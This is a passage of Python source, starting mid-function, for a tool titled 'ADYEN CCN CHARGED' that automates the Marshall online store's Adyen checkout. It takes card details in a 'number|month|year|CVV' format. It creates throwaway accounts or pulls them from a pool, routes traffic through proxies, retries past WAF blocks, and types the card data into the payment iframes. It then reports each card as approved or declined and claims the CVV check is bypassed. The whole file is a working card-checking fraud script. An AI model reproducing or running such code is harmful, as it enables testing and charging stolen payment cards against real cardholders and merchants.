            page.goto(BASE + "/us/en/checkout", wait_until="domcontentloaded", timeout=60000)
            page.wait_for_timeout(5000)
            
            # Eliminar banner de cookies
            try:
                page.evaluate("""
                    () => {
                        const aside = document.getElementById('usercentrics-cmp-ui');
                        if (aside) aside.remove();
                        const overlays = document.querySelectorAll('[data-nosnippet]');
                        overlays.forEach(o => o.remove());
                        const allElements = document.querySelectorAll('*');
                        allElements.forEach(el => {
                            const style = window.getComputedStyle(el);
                            if (style.position === 'fixed' && parseInt(style.zIndex) > 9999) {
                                el.remove();
                            }
                        });
                    }
                """)
                page.wait_for_timeout(1000)
            except:
                pass
            
            current_url = page.url
            
            # Completar shipping si es necesario
            if "shippingMethods" in current_url or "shipping" in current_url:
                try:
                    # Seleccionar método de envío (FedEx 2DAY)
                    shipping_radio = page.locator('input[value="Fedex 2DAY"]')
                    if shipping_radio.count() > 0:
                        shipping_radio.first.check(force=True)
                    
                    page.wait_for_timeout(1000)
                    
                    # Hacer submit del formulario
                    page.evaluate("""
                        () => {
                            const form = document.querySelector('form.shipping-method-form');
                            if (form) {
                                form.submit();
                                return true;
                            }
                            const btns = Array.from(document.querySelectorAll('button[type="submit"]'));
                            for (const btn of btns) {
                                btn.style.display = 'block';
                                btn.style.visibility = 'visible';
                                btn.style.opacity = '1';
                                btn.click();
                                return true;
                            }
                            return false;
                        }
                    """)
                    
                    # Esperar a que la página cambie
                    try:
                        page.wait_for_url("**/checkout**", timeout=10000)
                        page.wait_for_timeout(3000)
                    except:
                        pass
                    
                    current_url = page.url
                    
                    # Si seguimos en shippingMethods, intentar navegación directa
                    if "shippingMethods" in current_url:
                        page.goto(BASE + "/us/en/checkout?stage=payment", wait_until="domcontentloaded", timeout=30000)
                        page.wait_for_timeout(5000)
                        current_url = page.url
                
                except:
                    pass
            
            # Esperar a que cargue el formulario de payment
            if "stage=payment" not in current_url:
                page.goto(BASE + "/us/en/checkout?stage=payment", wait_until="domcontentloaded", timeout=30000)
                page.wait_for_timeout(5000)
                current_url = page.url
            
            try:
                page.wait_for_selector('form#dwfrm_billing', timeout=15000)
            except:
                return {"success": False, "error": "Payment form not found", "url": page.url}
            
            # Activar la sección de payment
            try:
                page.evaluate("""
                    () => {
                        const form = document.getElementById('dwfrm_billing');
                        if (form) {
                            form.scrollIntoView({behavior: 'smooth', block: 'center'});
                        }
                    }
                """)
                page.wait_for_timeout(2000)
                
                page.evaluate("""
                    () => {
                        const paymentSection = document.querySelector('[data-section="payment"], .checkout__section.payment');
                        if (paymentSection) {
                            paymentSection.click();
                        }
                        const paymentHeader = document.querySelector('.payment .checkout__section-header, [data-section="payment"] .checkout__section-header');
                        if (paymentHeader) {
                            paymentHeader.click();
                        }
                    }
                """)
                page.wait_for_timeout(2000)
            except:
                pass
            
            # Esperar a que los iframes de Adyen se carguen
            try:
                page.wait_for_selector('iframe[title*="Iframe for secured"]', state="attached", timeout=15000)
                page.wait_for_timeout(3000)
            except:
                adyen_iframes = page.query_selector_all('iframe[src*="adyen"]')
                if len(adyen_iframes) > 0:
                    page.wait_for_timeout(3000)
                else:
                    return {"success": False, "error": "Adyen iframes not loaded", "url": page.url}
            
            # Formatear fecha de expiración
            if len(cc_exp_year) == 2:
                cc_exp_year = "20" + cc_exp_year
            exp_formatted = f"{cc_exp_month}/{cc_exp_year[2:]}"
            
            # Eliminar banner de cookies por si reapareció
            try:
                page.evaluate("""
                    () => {
                        const aside = document.getElementById('usercentrics-cmp-ui');
                        if (aside) aside.remove();
                        const overlays = document.querySelectorAll('[data-nosnippet]');
                        overlays.forEach(o => o.remove());
                    }
                """)
                page.wait_for_timeout(500)
            except:
                pass
            
            # Obtener todos los frames de Adyen
            adyen_frames = []
            for frame in page.frames:
                if 'securedfields' in frame.url.lower() or 'adyen' in frame.url.lower():
                    adyen_frames.append(frame)
            
            # Esperar un poco más para que todos los iframes se carguen
            page.wait_for_timeout(3000)
            
            # 1. Tipear número de tarjeta
            card_frame = None
            for frame in adyen_frames:
                try:
                    card_input = frame.locator('input[id*="encryptedCardNumber"]')
                    if card_input.count() > 0:
                        card_frame = frame
                        break
                except:
                    pass
            
            if card_frame:
                try:
                    page.locator('[data-cse="encryptedCardNumber"]').click(force=True)
                    page.wait_for_timeout(500)
                    page.keyboard.type(cc_number, delay=50)
                    page.wait_for_timeout(1000)
                except:
                    pass
            
            # 2. Tipear fecha de expiración
            exp_frame = None
            for frame in adyen_frames:
                try:
                    exp_input = frame.locator('input[id*="encryptedExpiryDate"]')
                    if exp_input.count() > 0:
                        exp_frame = frame
                        break
                except:
                    pass
            
            if exp_frame:
                try:
                    page.locator('[data-cse="encryptedExpiryDate"]').click(force=True)
                    page.wait_for_timeout(500)
                    page.keyboard.type(exp_formatted, delay=50)
                    page.wait_for_timeout(1000)
                except:
                    pass
            else:
                try:
                    page.locator('[data-cse="encryptedExpiryDate"]').click(force=True)
                    page.wait_for_timeout(500)
                    page.keyboard.type(exp_formatted, delay=50)
                    page.wait_for_timeout(1000)
                except:
                    pass
            
            # 3. Tipear CVV
            cvv_frame = None
            for frame in adyen_frames:
                try:
                    cvv_input = frame.locator('input[id*="encryptedSecurityCode"]')
                    if cvv_input.count() > 0:
                        cvv_frame = frame
                        break
                except:
                    pass
            
            if cvv_frame:
                try:
                    cvv_frame.evaluate("""
                        (value) => {
                            const input = document.querySelector('input[id*="encryptedSecurityCode"]');
                            if (input) {
                                input.focus();
                                input.value = value;
                                input.dispatchEvent(new Event('input', { bubbles: true }));
                                input.dispatchEvent(new Event('change', { bubbles: true }));
                            }
                        }
                    """, cc_cvv)
                    page.wait_for_timeout(1000)
                except:
                    pass
            else:
                try:
                    page.evaluate(f"""
                        (value) => {{
                            const input = document.querySelector('[data-cse="encryptedSecurityCode"] input');
                            if (input) {{
                                input.focus();
                                input.value = value;
                                input.dispatchEvent(new Event('input', {{ bubbles: true }}));
                                input.dispatchEvent(new Event('change', {{ bubbles: true }}));
                            }}
                        }}
                    """, cc_cvv)
                    page.wait_for_timeout(1000)
                except:
                    pass
            
            # 4. Llenar holder name
            if holder_name:
                try:
                    page.fill('input[name="holderName"]', holder_name, force=True)
                except:
                    pass
            
            # Esperar a que Adyen genere el adyenStateData real
            page.wait_for_timeout(5000)
            
            # Intentar hacer submit del formulario
            try:
                submit_result = page.evaluate("""
                    () => {
                        const btn = document.querySelector('button[type="submit"][value="submit-payment"]');
                        if (btn) {
                            btn.scrollIntoView({behavior: 'smooth', block: 'center'});
                            btn.click();
                            return {found: true, text: btn.textContent.trim()};
                        }
                        return {found: false};
                    }
                """)
            except:
                pass
            
            # Esperar respuesta del servidor
            page.wait_for_timeout(10000)
            
            final_url = page.url
            
            # Capturar la respuesta real del servidor
            checkout_data = page.evaluate("""
                () => {
                    const orderSuccess = window.location.href.includes('/order') || 
                                        window.location.href.includes('/confirmation');
                    const errorMsg = document.querySelector('.error-message, .alert-danger');
                    const orderData = {};
                    const orderNo = document.querySelector('[data-order-number], .order-number');
                    if (orderNo) orderData.orderNumber = orderNo.textContent.trim();
                    
                    return {
                        success: orderSuccess,
                        url: window.location.href,
                        error: errorMsg ? errorMsg.textContent.trim() : null,
                        orderData: orderData
                    };
                }
            """)
            
            # Solo devolver éxito si el servidor lo confirmó
            if checkout_data.get('success'):
                return {
                    "success": True,
                    "url": final_url,
                    "checkout_data": checkout_data.get('orderData', {}),
                    "order_id": checkout_data.get('orderData', {}).get('orderNumber', 'N/A')
                }
            else:
                return {
                    "success": False,
                    "error": checkout_data.get('error', 'Payment not confirmed'),
                    "url": final_url
                }
    
    except Exception as e:
        return {"success": False, "error": str(e)}


def _reintentar(fn, *args, intentos=5, **kwargs):
    """Reintenta una llamada ante WAF/red (JSONDecodeError, ConnectionError, Timeout)."""
    last = None
    for i in range(1, intentos + 1):
        try:
            return fn(*args, **kwargs)
        except (requests.exceptions.JSONDecodeError,
                requests.exceptions.ConnectionError,
                requests.exceptions.Timeout,
                RuntimeError) as e:
            last = e
            print(f"  [WARN] Reintentando ({i}/{intentos}): {type(e).__name__}: {str(e)[:80]}")
            time.sleep(2 + i * 3)
    raise last


def main():
    global _current_email, _current_password
    
    print(_c("  ADYEN CCN CHARGED", f"{BOLD}{GREEN}"))

    # Sesion HTTP (con proxy si corresponde) ANTES de crear la cuenta
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                      "Accept-Language": "en-US,en;q=0.9", "Accept-Encoding": "identity"})
    s.cookies.set("locale_path", "/us/en", domain=".marshall.com")

    px = _proxy_env()
    if px:
        s.proxies = _session_proxies(px)
        print(f"  [INFO] Proxy: ON")

    # Intentar cargar cuenta guardada desde archivo
    if not _current_email:
        if not cargar_cuenta_guardada():
            # No hay cuenta guardada válida, crear una nueva (hasta 3 intentos)
            creada = False
            try:
                for intento in range(1, 4):
                    obtener_email_guerrilla()
                    if crear_cuenta_marshall(s):
                        creada = True
                        break
                    print(f"  [WARN] No se pudo crear/verificar la cuenta (intento {intento}/3)")
                    _current_email = None
            except Exception as e:
                print(f"  [WARN] Error creando la cuenta: {type(e).__name__}: {e}")
                _current_email = None
            if not creada:
                print("  [INFO] Usando el pool de cuentas de GitHub...")
                if not usar_cuenta_del_pool():
                    print("  [ERROR] No se pudo crear/verificar la cuenta de Marshall")
                    return
    
    print(f"  Email: {_current_email}")

    cc_in = sys.argv[1] if len(sys.argv) > 1 else input("\n  CC: ").strip()
    parts = [p.strip() for p in cc_in.split("|")]

    if len(parts) != 4:
        print("  ERR: Formato NUMERO|MES|ANO|CVV")
        return

    cc = {
        "num": parts[0].replace(" ", ""),
        "exp_m": parts[1].zfill(2),
        "exp_y": parts[2] if len(parts[2]) == 4 else f"20{parts[2]}",
        "cvv": parts[3]
    }
    print(f"\n  CC: {cc['num'][:6]}****{cc['num'][-4:]} | Exp: {cc['exp_m']}/{cc['exp_y']} | CVV: {cc['cvv']}")

    # 1. Auth (con rotacion de cuenta si falla)
    token = cid = None
    for _intento_auth in range(2):
        try:
            token, cid = _reintentar(do_auth, s)
        except Exception as e:
            print(f"  [WARN] Auth: {type(e).__name__}: {e}")
            token = None
        if token:
            break
        print("  [INFO] Probando otra cuenta del pool...")
        if not usar_cuenta_del_pool():
            break
    if not token:
        print("\n  ERR: Auth fallido")
        return

    # 2. Basket (crear carrito)
    bid = _reintentar(do_basket, s, token, cid)
    if not bid:
        print("\n  [X] Basket fallido")
        return
    
    # 3. Agregar producto al carrito
    basket = _reintentar(do_add_item, s, token, bid)
    if not basket:
        print("\n  [X] Agregar item fallido")
        return
    
    # 4. Shipping + Billing
    _reintentar(do_shipping_billing, s, token, bid)
    
    # 5. Checkout COMPLETO en el navegador (NO usar API para payment)
    # La extensión Dot Bypasser bypasea el CVV automáticamente
    
    browser_result = do_checkout_browser_full(
        s,  # session para copiar cookies
        cc["num"], cc["exp_m"], cc["exp_y"], cc["cvv"],
        "John Smith", ADDR, _current_email, _current_password,
    )
    
    if browser_result and browser_result.get('success'):
        print("\n" + _c("  [APPROVED]", f"{BOLD}{GREEN}"))
        
        # Incrementar contador de verificaciones
        verificar_rotacion_cuenta()
        
        # Extraer información de la orden de la respuesta real
        checkout_resp = browser_result.get('checkout_data', {})
        
        result = {
            "checkout": checkout_resp,
            "basket": {
                "basketId": bid,
                "product": basket.get("productItems",[{}])[0].get("productName","") if basket else "",
                "orderTotal": basket.get("orderTotal",0) if basket else 0,
            },
            "payment_method": "Adyen Component (real, desde navegador)",
            "cvv_bypassed": True,
            "order_id": checkout_resp.get('orderID', browser_result.get('order_id', 'N/A')),
            "url_final": browser_result.get('url', 'N/A'),
            "email": _current_email,
            "verificaciones_usadas": _verification_count
        }
        
        result_str = json.dumps(result, indent=2, ensure_ascii=False)
        print(_c(result_str, GREEN))
        return
    
    # Si el checkout en navegador falló, no hay fallback - el pago no se procesó
    print("\n" + _c("  [DECLINED]", f"{BOLD}{RED}"))
    if browser_result:
        print(_c(f"  Error: {browser_result.get('error', 'Unknown')}", RED))
        print(f"  URL: {browser_result.get('url', 'N/A')}")


if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        import traceback
        traceback.print_exc()
        print(f"\n  ERR: {type(e).__name__}: {e}")
